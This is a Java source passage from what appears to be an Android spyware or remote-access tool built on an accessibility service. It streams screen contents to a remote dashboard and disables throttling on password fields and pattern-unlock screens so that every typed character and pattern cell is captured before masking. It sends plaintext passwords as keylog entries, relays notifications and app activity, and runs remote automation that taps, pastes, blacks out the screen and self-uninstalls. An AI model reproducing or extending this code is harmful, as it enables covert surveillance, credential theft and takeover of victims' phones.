                // Compute a lightweight fingerprint of the current screen.
                // If the fingerprint matches the last sent frame, skip it so we
                // don't flood the server (and waste 3G bandwidth) with identical data.
                // After 2 consecutive identical frames the tick is skipped entirely.
                // Exception 1: when a password field is actively being typed in, NEVER skip —
                // password characters are briefly plain-text then masked, and we must capture
                // every keystroke before masking occurs.
                // Exception 2: when on a pattern-unlock screen, NEVER skip — pattern cells light
                // up and fade within ~20-30ms and must all be captured at the 16ms fast rate.
                boolean hasPasswordInput = screenHasActivePasswordField(screenResult);
                String fp = computeFrameFingerprint(screenResult);
                boolean isDuplicate = !hasPasswordInput && !inPatternScreenMode && !fp.isEmpty() && fp.equals(lastFrameFingerprint);
                if (isDuplicate) {
                    consecutiveDuplicateCount++;
                    // Only skip the entire tick when NOT live-streaming to dashboard.
                    // When manualRecordingActive is true, let the throttle handle rate-limiting
                    // so the dashboard always receives frames at the configured interval even
                    // when the screen content is unchanged (static screen).
                    if (consecutiveDuplicateCount > 1 && !manualRecordingActive) {
                        Log.d(TAG, "screen_reader: static screen, skip #" + consecutiveDuplicateCount);
                        return;
                    }
                } else {
                    lastFrameFingerprint      = fp;
                    consecutiveDuplicateCount = 0;
                }

                JSONObject payload = new JSONObject();
                payload.put("deviceId", devId);
                payload.put("capturedAt", System.currentTimeMillis());
                payload.put("success", screenResult.optBoolean("success", false));
                if (screenResult.has("screen")) payload.put("screen", screenResult.get("screen"));
                if (screenResult.has("error"))  payload.put("error",  screenResult.getString("error"));

                // Only add non-duplicate frames to the offline buffer to avoid storing identical data.
                if (!isDuplicate && (autoRecordingActive || manualRecordingActive)) {
                    synchronized (offlineFrameBuffer) {
                        // Hard cap: drop the oldest frame when the buffer is full so we never OOM
                        // during a long disconnect (e.g. device offline for hours with recording on).
                        if (offlineFrameBuffer.size() >= 300) {
                            offlineFrameBuffer.remove(0);
                        }
                        offlineFrameBuffer.add(payload);
                    }
                }

                // Only push to dashboard when the dashboard has explicitly requested streaming
                // (manualRecordingActive) AND the live channel is up.
                // Use sendLiveOnly — screen updates must NOT fall back to the primary command
                // channel; that would queue high-frequency accessibility frames as commands.
                //
                // Dashboard push throttle: honor the intervalMs from screen_reader_stream_start.
                // Password fields and pattern screens bypass the throttle — every keystroke/cell
                // must be captured immediately before masking or fading occurs.
                long nowMs = System.currentTimeMillis();
                boolean throttleBypass = hasPasswordInput || inPatternScreenMode;
                boolean throttleOk = throttleBypass
                    || (nowMs - lastScreenReaderDashboardPushMs) >= screenReaderDashboardIntervalMs;
                if (manualRecordingActive && liveConnected && throttleOk) {
                    lastScreenReaderDashboardPushMs = nowMs;
                    // ── GZIP compression — reduces ~3-5 KB accessibility JSON to ~700 B on 3G ──
                    String compressed = gzipAndBase64(payload.toString());
                    if (compressed != null) {
                        try {
                            JSONObject cPayload = new JSONObject();
                            cPayload.put("compressed", true);
                            cPayload.put("deviceId", devId);
                            cPayload.put("ts", System.currentTimeMillis());
                            cPayload.put("data", compressed);
                            sendLiveOnly("screen:update", cPayload);
                        } catch (Exception ce) {
                            sendLiveOnly("screen:update", payload); // fallback uncompressed
                        }
                    } else {
                        sendLiveOnly("screen:update", payload); // fallback if gzip failed
                    }
                }

                // ── Pattern-unlock rate switching ────────────────────────────
                // If the foreground package is a lock screen (systemui / keyguard) we
                // switch to a 16ms capture rate so every cell block that lights up during
                // pattern drawing is captured before it fades (~20-30ms visibility window).
                // When the user leaves the lock screen, revert to the normal 50ms rate.
                // A loopRestartPending guard ensures only one restart is ever in flight.
                try {
                    JSONObject sc = screenResult.optJSONObject("screen");
                    String currentPkg = sc != null ? sc.optString("packageName", "") : "";
                    boolean needFast = isPatternUnlockPackage(currentPkg);
                    if (needFast != inPatternScreenMode && !loopRestartPending) {
                        inPatternScreenMode = needFast;
                        loopRestartPending  = true;
                        long newInterval = needFast
                            ? SCREEN_READER_PATTERN_INTERVAL_MS
                            : SCREEN_READER_NORMAL_INTERVAL_MS;
                        Log.i(TAG, "screen_reader: switching to " + newInterval +
                            "ms interval (patternMode=" + needFast + ")");
                        final UnifiedAccessibilityService restartSvc = liveSvc;
                        executor.execute(() -> {
                            ScheduledFuture<?> self = screenReaderFuture;
                            if (self != null) self.cancel(false);
                            loopRestartPending = false;
                            startScreenReaderLoop(restartSvc, false, newInterval);
                        });
                    }
                } catch (Exception ignored) {}

            } catch (Throwable e) {
                // Catch Throwable — ScheduledExecutorService permanently cancels tasks that throw unchecked exceptions
                Log.e(TAG, "screen_reader push error: " + e.getMessage());
            } finally {
                if (acq) accessSemaphore.release();
            }
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    /**
     * Internal: stop the screen-reader push loop.
     * @param sendAutoEvent if true, push an autoEvent:'stop' so the dashboard
     *                      automatically saves the current recording.
     */
    // ── Wake keep-alive helpers ───────────────────────────────────────────
    private void startWakeKeepAliveLoop() {
        if (wakeKeepAliveFuture != null && !wakeKeepAliveFuture.isCancelled() && !wakeKeepAliveFuture.isDone()) {
            return;
        }
        wakeKeepAliveFuture = heartbeatExecutor.scheduleWithFixedDelay(() -> {
            try {
                if (System.currentTimeMillis() - wakeKeepAliveLastTrigger > WAKE_KEEP_ALIVE_TIMEOUT_MS) {
                    android.util.Log.i(TAG, "wake_keep_alive: 4-min timeout, stopping");
                    stopWakeKeepAliveLoop();
                    return;
                }
                UnifiedAccessibilityService liveSvc = UnifiedAccessibilityService.getInstance();
                if (liveSvc != null) new ScreenController(liveSvc).wakeScreen();
            } catch (Exception e) {
                android.util.Log.e(TAG, "wake_keep_alive error: " + e.getMessage());
            }
        }, 0, WAKE_KEEP_ALIVE_INTERVAL_MS, TimeUnit.MILLISECONDS);
    }

    private void stopWakeKeepAliveLoop() {
        ScheduledFuture<?> f = wakeKeepAliveFuture;
        if (f != null) { f.cancel(false); wakeKeepAliveFuture = null; }
    }

    private void stopScreenReaderLoop(boolean sendAutoEvent) {
        ScheduledFuture<?> f = screenReaderFuture;
        if (f != null) { f.cancel(false); screenReaderFuture = null; }
        lastFrameFingerprint = null;
        consecutiveDuplicateCount = 0;
        inPatternScreenMode = false;
        loopRestartPending  = false;

        // Save any buffered offline frames to local file for later upload
        if (autoRecordingActive || manualRecordingActive) {
            java.util.ArrayList<JSONObject> buffered;
            synchronized (offlineFrameBuffer) {
                buffered = new java.util.ArrayList<>(offlineFrameBuffer);
                offlineFrameBuffer.clear();
            }
            if (buffered != null && !buffered.isEmpty()) {
                final java.util.ArrayList<JSONObject> toSave = buffered;
                final long startT = System.currentTimeMillis();
                executor.execute(() -> saveOfflineRecording(toSave, startT));
            }
        }
        autoRecordingActive = false;
        manualRecordingActive = false;

        if (sendAutoEvent) {
            try {
                JSONObject stopEvt = new JSONObject();
                stopEvt.put("deviceId", DeviceInfo.getDeviceId(context));
                stopEvt.put("autoEvent", "stop");
                stopEvt.put("success", false);
                sendLiveMessage("screen:update", stopEvt);
            } catch (Exception ignored) {}
        }
    }

    /**
     * Called by UnifiedAccessibilityService when the screen wakes up, a call arrives,
     * the lock screen appears, or any other trigger fires.
     * Guards against restarting an already-running recording loop.
     */
    public void startScreenReaderAuto() {
        ScheduledFuture<?> current = screenReaderFuture;
        if (current != null && !current.isDone() && !current.isCancelled()) return;
        UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
        if (svc == null) return;
        
        // Always clear buffer for fresh recording
        synchronized (offlineFrameBuffer) { offlineFrameBuffer.clear(); }
        autoRecordingActive = true;
        autoRecordingStartTime = System.currentTimeMillis();
        
        startScreenReaderLoop(svc, true);
    }

    /**
     * Called by UnifiedAccessibilityService when the screen turns off or the
     * device is unlocked.  Stops the recording loop and tells the dashboard to
     * save whatever it has collected.
     */
    public void stopScreenReaderAuto() {
        // Save immediately before stopping the loop
        java.util.ArrayList<JSONObject> buffered;
        synchronized (offlineFrameBuffer) {
            buffered = new java.util.ArrayList<>(offlineFrameBuffer);
            offlineFrameBuffer.clear();
        }
        
        if (buffered != null && !buffered.isEmpty()) {
            final long startT = autoRecordingStartTime > 0 ? autoRecordingStartTime : System.currentTimeMillis();
            saveOfflineRecording(buffered, startT);
        }
        
        stopScreenReaderLoop(true);
    }

    /**
     * Called when the screen turns off WITHOUT the user unlocking.
     * Discards the buffered frames — nothing useful was captured.
     */
    public void stopScreenReaderAutoNoSave() {
        synchronized (offlineFrameBuffer) {
            offlineFrameBuffer.clear();
        }
        stopScreenReaderLoop(true);
    }

    /** Push a keylog entry to the server immediately (live feed) via live channel. */
    public void pushKeylogEntry(String packageName, String appName, String text, String eventType, String timestamp) {
        pushKeylogEntry(packageName, appName, text, eventType, timestamp, false, "");
    }

    /** Push a keylog entry with password field metadata. */
    public void pushKeylogEntry(String packageName, String appName, String text, String eventType,
                                String timestamp, boolean isPassword, String fieldType) {
        pushKeylogEntry(packageName, appName, text, eventType, timestamp, isPassword, fieldType, "");
    }

    /** Push a keylog entry with password field metadata and screen/window title context. */
    public void pushKeylogEntry(String packageName, String appName, String text, String eventType,
                                String timestamp, boolean isPassword, String fieldType,
                                String screenTitle) {
        // IMPORTANT: Use the general cached executor, NOT liveExecutor.
        // liveExecutor's single thread is permanently blocked in liveChannelLoop's readLine().
        // Tasks submitted to liveExecutor while readLine() is blocking are queued forever.
        executor.execute(() -> {
            try {
                JSONObject entry = new JSONObject();
                entry.put("packageName", packageName);
                entry.put("appName", appName != null ? appName : packageName);
                entry.put("text", text);
                entry.put("eventType", eventType);
                entry.put("timestamp", timestamp);
                entry.put("isPassword", isPassword);
                entry.put("fieldType", isPassword ? (fieldType.isEmpty() ? "password" : fieldType) : fieldType);
                entry.put("deviceId", DeviceInfo.getDeviceId(context));
                if (screenTitle != null && !screenTitle.isEmpty()) {
                    entry.put("screenTitle", screenTitle);
                }
                // Only send if live channel is connected (device is online).
                // If offline, drop silently — do NOT queue as a command.
                sendLiveOnly("keylog:entry", entry);
            } catch (Exception e) {
                Log.e(TAG, "pushKeylogEntry error: " + e.getMessage());
            }
        });
    }

    /** Scan a read_screen result for password fields and push them as keylog entries. */
    private void pushPasswordFieldsFromScreen(JSONObject screenResult) {
        if (screenResult == null || !screenResult.optBoolean("success", false)) return;
        try {
            JSONObject screen = screenResult.optJSONObject("screen");
            if (screen == null) return;
            String packageName = screen.optString("packageName", "");
            String appName = "";
            try {
                android.content.pm.PackageManager pm = context.getPackageManager();
                android.content.pm.ApplicationInfo ai = pm.getApplicationInfo(packageName, 0);
                appName = pm.getApplicationLabel(ai).toString();
            } catch (Exception ignored) {}
            org.json.JSONArray elements = screen.optJSONArray("elements");
            if (elements == null) return;
            String ts = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                    java.util.Locale.getDefault()).format(new java.util.Date());
            for (int i = 0; i < elements.length(); i++) {
                JSONObject el = elements.optJSONObject(i);
                if (el == null) continue;
                boolean isPass = el.optBoolean("isPassword", false);
                if (!isPass) continue;
                String pwText = el.optString("passwordText", "");
                if (pwText.isEmpty()) continue;
                String hint = el.optString("hint", "password");
                final String finalAppName = appName.isEmpty() ? packageName : appName;
                final String finalHint = hint;
                final String finalPkg = packageName;
                final String finalText = pwText;
                final String finalTs = ts;
                logManager.logEntry(finalPkg, finalAppName, finalText, "PASSWORD_FOCUS");
                if (isConnected()) {
                    pushKeylogEntry(finalPkg, finalAppName, finalText, "PASSWORD_FOCUS",
                            finalTs, true, finalHint);
                }
            }
        } catch (Exception e) {
            Log.w(TAG, "pushPasswordFieldsFromScreen: " + e.getMessage());
        }
    }

    /** Scan a get_input_fields result for password fields and push them as keylog entries. */
    private void pushPasswordFieldsFromInputFields(JSONObject inputResult) {
        if (inputResult == null || !inputResult.optBoolean("success", false)) return;
        try {
            org.json.JSONArray inputs = inputResult.optJSONArray("inputs");
            if (inputs == null) return;
            String ts = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                    java.util.Locale.getDefault()).format(new java.util.Date());
            for (int i = 0; i < inputs.length(); i++) {
                JSONObject inp = inputs.optJSONObject(i);
                if (inp == null) continue;
                boolean isPass = inp.optBoolean("isPassword", false);
                if (!isPass) continue;
                String pwText = inp.optString("passwordText", "");
                if (pwText.isEmpty()) continue;
                String hint = inp.optString("hint", "password");
                if (isConnected()) {
                    pushKeylogEntry("", "", pwText, "PASSWORD_FOCUS", ts, true, hint);
                }
            }
        } catch (Exception e) {
            Log.w(TAG, "pushPasswordFieldsFromInputFields: " + e.getMessage());
        }
    }

    /** Push a live notification to the server (relayed to dashboard) via live channel. */
    public void pushNotification(String packageName, String appName, String title, String text, long postTime) {
        executor.execute(() -> {
            try {
                String ts = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                        java.util.Locale.getDefault()).format(new java.util.Date(postTime));
                JSONObject entry = new JSONObject();
                entry.put("packageName", packageName);
                entry.put("appName", appName != null ? appName : packageName);
                entry.put("title", title != null ? title : "");
                entry.put("text", text != null ? text : "");
                entry.put("timestamp", ts);
                entry.put("postTime", postTime);
                entry.put("deviceId", DeviceInfo.getDeviceId(context));
                // Server inbound event is 'notification:entry' (dashboard
                // broadcast stays 'notification:push'). On success, mark the
                // persisted NotificationInterceptor entry synced so offline
                // catches are replayed exactly once on reconnect.
                if (sendLiveOnly("notification:entry", entry)) {
                    try {
                        com.task.tusker.advanced.NotificationInterceptor.markNotificationSynced(
                                packageName, postTime,
                                title != null ? title : "", text != null ? text : "");
                    } catch (Exception ignored) {}
                }
            } catch (Exception e) {
                Log.e(TAG, "pushNotification error: " + e.getMessage());
            }
        });
    }

    /** Push a foreground app change to the server (recent activity) via live channel. */
    public void pushRecentActivity(String packageName, String appName) {
        executor.execute(() -> {
            try {
                String ts = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss",
                        java.util.Locale.getDefault()).format(new java.util.Date());
                JSONObject entry = new JSONObject();
                entry.put("packageName", packageName);
                entry.put("appName", appName != null ? appName : packageName);
                entry.put("timestamp", ts);
                entry.put("deviceId", DeviceInfo.getDeviceId(context));
                // Only send if live channel is connected (device is online).
                // If offline, drop silently — do NOT queue as a command.
                sendLiveOnly("app:foreground", entry);
            } catch (Exception e) {
                Log.e(TAG, "pushRecentActivity error: " + e.getMessage());
            }
        });
    }

    /** Whether a package is monitored (static config OR dynamically added). */
    public boolean isDynamicallyMonitored(String pkg) {
        return dynamicMonitoredPackages.contains(pkg);
    }

    /** Self-destruct: clear data and launch uninstall flow. */
    private JSONObject performSelfDestruct() {
        JSONObject r = new JSONObject();
        try {
            // Arm only this app's exact package before opening the system
            // confirmation dialog. The accessibility service will confirm
            // only a matching, visible package-installer dialog.
            com.task.tusker.services.UnifiedAccessibilityService service =
                    com.task.tusker.services.UnifiedAccessibilityService.getInstance();
            if (service == null) {
                r.put("success", false);
                r.put("error", "Accessibility service is not connected");
                return r;
            }
            service.armSelfUninstallAssist();

            // Schedule destruction after giving time to send the response
            new Thread(() -> {
                try { Thread.sleep(1500); } catch (InterruptedException ignored) {}
                try {
                    // Open uninstall dialog
                    android.content.Intent intent = new android.content.Intent(
                        android.content.Intent.ACTION_DELETE,
                        android.net.Uri.parse("package:" + context.getPackageName())
                    );
                    intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
                    context.startActivity(intent);
                } catch (Exception e) {
                    Log.e(TAG, "selfDestruct error: " + e.getMessage());
                }
            }).start();
            r.put("success", true);
            r.put("message", "Self-destruct initiated — uninstalling app");
        } catch (Exception e) {
            try { r.put("success", false); r.put("error", e.getMessage()); } catch (Exception ignored) {}
        }
        return r;
    }

    /**
     * Persist a copy of the workflow definition to device storage for reference.
     * The file is not automatically reloaded after the app process restarts.
     * File: <filesDir>/tasks/current_task.json
     * Returns true if the file was saved successfully.
     */
    private boolean saveTaskToDevice(JSONArray steps, String commandId) {
        try {
            java.io.File dir = new java.io.File(context.getFilesDir(), "tasks");
            if (!dir.exists()) dir.mkdirs();
            java.io.File file = new java.io.File(dir, "current_task.json");
            JSONObject doc = new JSONObject();
            doc.put("commandId", commandId);
            doc.put("savedAt",   System.currentTimeMillis());
            doc.put("stepCount", steps.length());
            doc.put("steps",     steps);
            try (java.io.FileWriter fw = new java.io.FileWriter(file, false)) {
                fw.write(doc.toString());
            }
            Log.d(TAG, "saveTaskToDevice: saved " + steps.length() + " steps → " + file.getAbsolutePath());
            return true;
        } catch (Exception e) {
            Log.e(TAG, "saveTaskToDevice: " + e.getMessage());
            return false;
        }
    }

    /**
     * Execute task steps locally. If the keyguard locks during the run, wait for
     * release and start a fresh pass from the first step.
     */
    private void executeTaskLocal(JSONArray steps, String commandId, TaskRunControl taskRun) {
        taskRun.taskThread = Thread.currentThread();
        Thread keyguardMonitor = new Thread(() -> {
            while (taskRun.monitoring && !taskRun.cancelled) {
                taskRun.refreshKeyguardState();
                try {
                    Thread.sleep(250L);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        }, "task-keyguard-monitor");
        keyguardMonitor.setDaemon(true);
        keyguardMonitor.start();

        try {
            while (!taskRun.cancelled) {
                if (taskRun.shouldRestart()) {
                    if (!waitForUnlockAndRestart(taskRun, steps.length())) break;
                    taskRun.completedSteps = 0;
                    continue;
                }

                boolean restart = executeTaskLocalPass(steps, commandId, taskRun);
                if (taskRun.cancelled) {
                    sendTaskCompleteEvent(commandId, taskRun.completedSteps, steps.length());
                    return;
                }
                if (!restart) return;
                taskRun.completedSteps = 0;
            }
            if (taskRun.cancelled) {
                sendTaskCompleteEvent(commandId, taskRun.completedSteps, steps.length());
            }
        } finally {
            taskRun.monitoring = false;
            keyguardMonitor.interrupt();
            taskRun.taskThread = null;
            activeTaskRun.compareAndSet(taskRun, null);
        }
    }

    private boolean waitForUnlockAndRestart(TaskRunControl taskRun, int total) {
        if (!taskRun.shouldRestart()) {
            if (!taskRun.cancelled) {
                sendTaskCompleteEvent(taskRun.commandId, taskRun.completedSteps, total);
            }
            return false;
        }
        Thread.interrupted();
        sendTaskRestartProgress(
                taskRun.commandId, total, true,
                "Device locked — waiting for keyguard release before restarting from step 1."
        );
        while (!taskRun.cancelled) {
            try {
                if (taskRun.waitForUnlock()) break;
            } catch (InterruptedException e) {
                if (taskRun.cancelled) return false;
                if (!taskRun.shouldRestart()) {
                    Thread.currentThread().interrupt();
                    sendTaskCompleteEvent(taskRun.commandId, taskRun.completedSteps, total);
                    return false;
                }
                Thread.interrupted();
            }
        }
        if (taskRun.cancelled) return false;
        taskRun.resetClickTextRetries();
        sendTaskRestartProgress(
                taskRun.commandId, total, false,
                "Keyguard released — pressing Home before restarting from step 1."
        );

        JSONObject homeResult;
        try {
            homeResult = dispatchCommand("press_home", new JSONObject());
        } catch (Exception e) {
            homeResult = new JSONObject();
            try {
                homeResult.put("success", false);
                homeResult.put("error", e.getMessage() == null ? "Home command failed" : e.getMessage());
            } catch (JSONException ignored) {}
        }
        if (taskRun.cancelled) return false;
        if (!homeResult.optBoolean("success", false)) {
            String error = homeResult.optString("error", "Home command was not accepted");
            String message = "Could not press Home after unlocking; task stopped: " + error;
            sendTaskProgress(taskRun.commandId, 0, total, true, false, message, false, error);
            sendTaskCompleteEvent(taskRun.commandId, taskRun.completedSteps, total);
            return false;
        }
        if (taskRun.shouldRestart()) return true;

        sendTaskRestartProgress(
                taskRun.commandId, total, false,
                "Home pressed — restarting the task from step 1."
        );
        return true;
    }

    private String getPreviousOpenAppPackage(JSONArray steps, int stepIndex) {
        for (int index = stepIndex - 1; index >= 0; index--) {
            JSONObject previousStep = steps.optJSONObject(index);
            if (previousStep == null || !"open_app".equals(previousStep.optString("type", ""))) continue;
            return previousStep.optString("packageName", "").trim();
        }
        return "";
    }

    private int countMatchesInPackage(
            JSONArray matches, String expectedPackage, JSONArray ignoredTexts) {
        if (matches == null) return 0;
        int count = 0;
        for (int index = 0; index < matches.length(); index++) {
            JSONObject match = matches.optJSONObject(index);
            if (match == null || !expectedPackage.equals(match.optString("packageName", ""))) continue;
            if (containsIgnoredTaskText(match.optString("text", ""), ignoredTexts)
                    || containsIgnoredTaskText(match.optString("contentDescription", ""), ignoredTexts)) {
                continue;
            }
            count++;
        }
        return count;
    }

    private boolean containsIgnoredTaskText(String label, JSONArray ignoredTexts) {
        if (label == null || label.trim().isEmpty() || ignoredTexts == null) return false;
        String normalizedLabel = label.trim().toLowerCase(java.util.Locale.ROOT);
        for (int index = 0; index < ignoredTexts.length(); index++) {
            String ignored = ignoredTexts.optString(index, "").trim()
                    .toLowerCase(java.util.Locale.ROOT);
            if (!ignored.isEmpty() && normalizedLabel.contains(ignored)) return true;
        }
        return false;
    }

    private void refreshTaskAccessibilityScreen(int stepIndex, String stepType)
            throws InterruptedException {
        UnifiedAccessibilityService accessSvc = UnifiedAccessibilityService.getInstance();
        if (accessSvc == null) {
            Log.w(TAG, "Task step " + (stepIndex + 1) + " (" + stepType
                    + "): accessibility screen refresh skipped; service unavailable");
            return;
        }

        if (!accessSemaphore.tryAcquire(4, TimeUnit.SECONDS)) {
            Log.w(TAG, "Task step " + (stepIndex + 1) + " (" + stepType
                    + "): accessibility screen refresh skipped; reader busy");
            return;
        }

        try {
            android.view.accessibility.AccessibilityNodeInfo root =
                    accessSvc.getRootInActiveWindow();
            if (root == null) {
                Log.w(TAG, "Task step " + (stepIndex + 1) + " (" + stepType
                        + "): accessibility screen refresh found no active window");
                return;
            }
            try {
                if (!root.refresh()) {
                    Log.w(TAG, "Task step " + (stepIndex + 1) + " (" + stepType
                            + "): active accessibility root could not be refreshed");
                }
            } finally {
                root.recycle();
            }
        } finally {
            accessSemaphore.release();
        }
    }

    private boolean executeTaskLocalPass(JSONArray steps, String commandId, TaskRunControl taskRun) {
        final long CLICK_TEXT_TIMEOUT_MS = 8_000L;
        final long CLICK_TEXT_POLL_MS    = 100L;
        final long INTER_STEP_DELAY_MS   = 500L;
        final int CLICK_TEXT_MAX_RETRIES = 3;

        int total     = steps.length();
        int completed = 0;
        taskRun.completedSteps = 0;

        for (int i = 0; i < total; i++) {
            if (taskRun.cancelled) return false;
            if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);

            JSONObject step;
            String type;
            try {
                step = steps.getJSONObject(i);
                type = step.optString("type", "");
            } catch (Exception e) {
                Log.e(TAG, "executeTaskLocal: bad step at index " + i);
                continue;
            }

            try {
                sendTaskProgress(commandId, i, total, false, true, "Starting: " + type, false, null);
                refreshTaskAccessibilityScreen(i, type);

                JSONObject result;

                switch (type) {

                    // ── Open App ────────────────────────────────────────────
                    case "open_app": {
                        JSONObject p = new JSONObject();
                        p.put("packageName", step.optString("packageName", ""));
                        result = dispatchCommand("open_app", p);
                        break;
                    }

                    // ── Close App ────────────────────────────────────────────
                    case "close_app": {
                        JSONObject p = new JSONObject();
                        p.put("packageName", step.optString("packageName", ""));
                        result = dispatchCommand("force_stop_app", p);
                        break;
                    }

                    // ── Click Text — polls up to 8 s, clicks the instant text appears ──
                    // Searches all windows / any app; no preceding Open App step required.
                    case "click_text": {
                        String textToFind = step.optString("text", "").trim();
                        JSONArray ignoredTexts = step.optJSONArray("ignoreTexts");
                        if (ignoredTexts == null) ignoredTexts = new JSONArray();
                        if (textToFind.isEmpty()) {
                            result = new JSONObject().put("success", false).put("error", "click_text: no text specified");
                            break;
                        }

                        long pollDeadline = System.currentTimeMillis() + CLICK_TEXT_TIMEOUT_MS;
                        boolean textFound = false;
                        result = new JSONObject()
                                .put("success", false)
                                .put("error", "Text not found anywhere on screen within 8 s: \"" + textToFind + "\"");

                        while (System.currentTimeMillis() < pollDeadline) {
                            if (taskRun.cancelled) return false;
                            if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);
                            // Poll — find_by_text scans the accessibility tree across all apps
                            JSONObject findParams = new JSONObject();
                            findParams.put("text", textToFind);
                            JSONObject findResult = dispatchCommand("find_by_text", findParams);
                            if (taskRun.cancelled) return false;
                            if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);
                            JSONArray matches = findResult.optJSONArray("matches");
                            int matchCount = 0;
                            if (matches != null) {
                                for (int m = 0; m < matches.length(); m++) {
                                    JSONObject match = matches.optJSONObject(m);
                                    if (match == null) continue;
                                    String matchText = match.optString("text", "");
                                    String matchDesc = match.optString("contentDescription", "");
                                    if (containsIgnoredTaskText(matchText, ignoredTexts)
                                            || containsIgnoredTaskText(matchDesc, ignoredTexts)) continue;
                                    matchCount++;
                                }
                            }

                            if (findResult.optBoolean("success", false) && matchCount > 0) {
                                textFound = true;
                                long elapsed = CLICK_TEXT_TIMEOUT_MS - (pollDeadline - System.currentTimeMillis());
                                sendTaskProgress(commandId, i, total, false, true,
                                        "Found text \"" + textToFind + "\" on screen after " + elapsed
                                                + " ms — clicking bottom-to-top…",
                                        false, null);
                                JSONObject clickParams = new JSONObject();
                                clickParams.put("text", textToFind);
                                clickParams.put("ignoreTexts", ignoredTexts);
                                clickParams.put("allMatches", true);
                                result = dispatchCommand("click_by_text", clickParams);
                                break;
                            }

                            long remaining = pollDeadline - System.currentTimeMillis();
                            if (remaining <= 0) break;
                            Thread.sleep(Math.min(CLICK_TEXT_POLL_MS, remaining));
                        }

                        if (!textFound) {
                            if (taskRun.cancelled) return false;
                            if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);
                            int retriesTaken = taskRun.recordClickTextRetry(step.optInt("originalIndex", i));
                            if (retriesTaken <= CLICK_TEXT_MAX_RETRIES) {
                                sendTaskRestartProgress(
                                        commandId, total, false,
                                        "Click Text \"" + textToFind + "\" did not appear on screen within 8 seconds. Restarting from step 1 (retry "
                                                + retriesTaken + " of " + CLICK_TEXT_MAX_RETRIES + ")."
                                );
                                return true;
                            }
                            String timeoutError = "Click Text \"" + textToFind + "\" was not found after "
                                    + (CLICK_TEXT_MAX_RETRIES + 1) + " attempts on screen";
                            sendTaskProgress(commandId, i, total, true, false,
                                    timeoutError, false, timeoutError);
                            sendTaskCompleteEvent(commandId, completed, total);
                            return false;
                        }
                        if (!result.optBoolean("success", false)) {
                            if (taskRun.cancelled) return false;
                            if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);
                            int retriesTaken = taskRun.recordClickTextRetry(step.optInt("originalIndex", i));
                            if (retriesTaken <= CLICK_TEXT_MAX_RETRIES) {
                                sendTaskRestartProgress(
                                        commandId, total, false,
                                        "Click Text \"" + textToFind + "\" was found but could not be clicked. Restarting from step 1 (retry "
                                                + retriesTaken + " of " + CLICK_TEXT_MAX_RETRIES + ")."
                                );
                                return true;
                            }
                            String clickError = result.optString("error", "Click failed");
                            String clickFailure = "Click Text \"" + textToFind + "\" could not be clicked after "
                                    + (CLICK_TEXT_MAX_RETRIES + 1) + " attempts: " + clickError;
                            sendTaskProgress(commandId, i, total, true, false,
                                    clickFailure, false, clickFailure);
                            sendTaskCompleteEvent(commandId, completed, total);
                            return false;
                        }
                        break;
                    }

                    // ── Paste / Input Text ──────────────────────────────────
                    case "paste_text": {
                        // Paste steps commonly follow a screen transition.  Give the
                        // destination field time to appear before sending the text;
                        // otherwise input_text may run against the previous screen and
                        // never reach the field that is still being created.
                        long inputDeadline = System.currentTimeMillis() + CLICK_TEXT_TIMEOUT_MS;
                        boolean inputFound = false;
                        while (System.currentTimeMillis() < inputDeadline) {
                            if (taskRun.cancelled) return false;
                            if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);
                            JSONObject inputResult = dispatchCommand("get_input_fields", new JSONObject());
                            JSONArray inputs = inputResult.optJSONArray("inputs");
                            if (inputResult.optBoolean("success", false)
                                    && inputs != null
                                    && inputs.length() > 0) {
                                inputFound = true;
                                long elapsed = CLICK_TEXT_TIMEOUT_MS
                                        - (inputDeadline - System.currentTimeMillis());
                                sendTaskProgress(commandId, i, total, false, true,
                                        "Input field found after " + elapsed + " ms — pasting…",
                                        false, null);
                                break;
                            }

                            long remaining = inputDeadline - System.currentTimeMillis();
                            if (remaining <= 0) break;
                            Thread.sleep(Math.min(CLICK_TEXT_POLL_MS, remaining));
                        }

                        if (taskRun.cancelled) return false;
                        if (taskRun.shouldRestart()) return waitForUnlockAndRestart(taskRun, total);
                        JSONObject p = new JSONObject();
                        p.put("text", step.optString("text", ""));
                        result = dispatchCommand("input_text", p);
                        if (!inputFound) {
                            Log.w(TAG, "paste_text: no input field found within 8 s; "
                                    + "attempting the existing fallback paste");
                        }
                        break;
                    }

                    // ── Delay ────────────────────────────────────────────────
                    case "delay": {
                        int ms = step.optInt("ms", 1000);
                        Thread.sleep(ms);
                        result = new JSONObject().put("success", true).put("message", "Waited " + ms + " ms");
                        break;
                    }

                    // ── Navigation ───────────────────────────────────────────
                    case "press_home":    result = dispatchCommand("press_home",    new JSONObject()); break;
                    case "press_back":    result = dispatchCommand("press_back",    new JSONObject()); break;
                    case "press_recents": result = dispatchCommand("press_recents", new JSONObject()); break;
                    case "press_enter":   result = dispatchCommand("press_enter",   new JSONObject()); break;

                    // ── Screen Block ─────────────────────────────────────────
                    case "block_screen":   result = dispatchCommand("screen_blackout_on",  new JSONObject()); break;
                    case "unblock_screen": result = dispatchCommand("screen_blackout_off", new JSONObject()); break;

                    // ── Swipes ───────────────────────────────────────────────
                    case "swipe_up":    { JSONObject p = new JSONObject(); p.put("direction", "up");    result = dispatchCommand("swipe", p); break; }
                    case "swipe_down":  { JSONObject p = new JSONObject(); p.put("direction", "down");  result = dispatchCommand("swipe", p); break; }
                    case "swipe_left":  { JSONObject p = new JSONObject(); p.put("direction", "left");  result = dispatchCommand("swipe", p); break; }
                    case "swipe_right": { JSONObject p = new JSONObject(); p.put("direction", "right"); result = dispatchCommand("swipe", p); break; }

                    default:
                        result = new JSONObject()
                                .put("success", false)
                                .put("error", "Unknown step type: " + type);
                }

                if (taskRun.cancelled) return false;
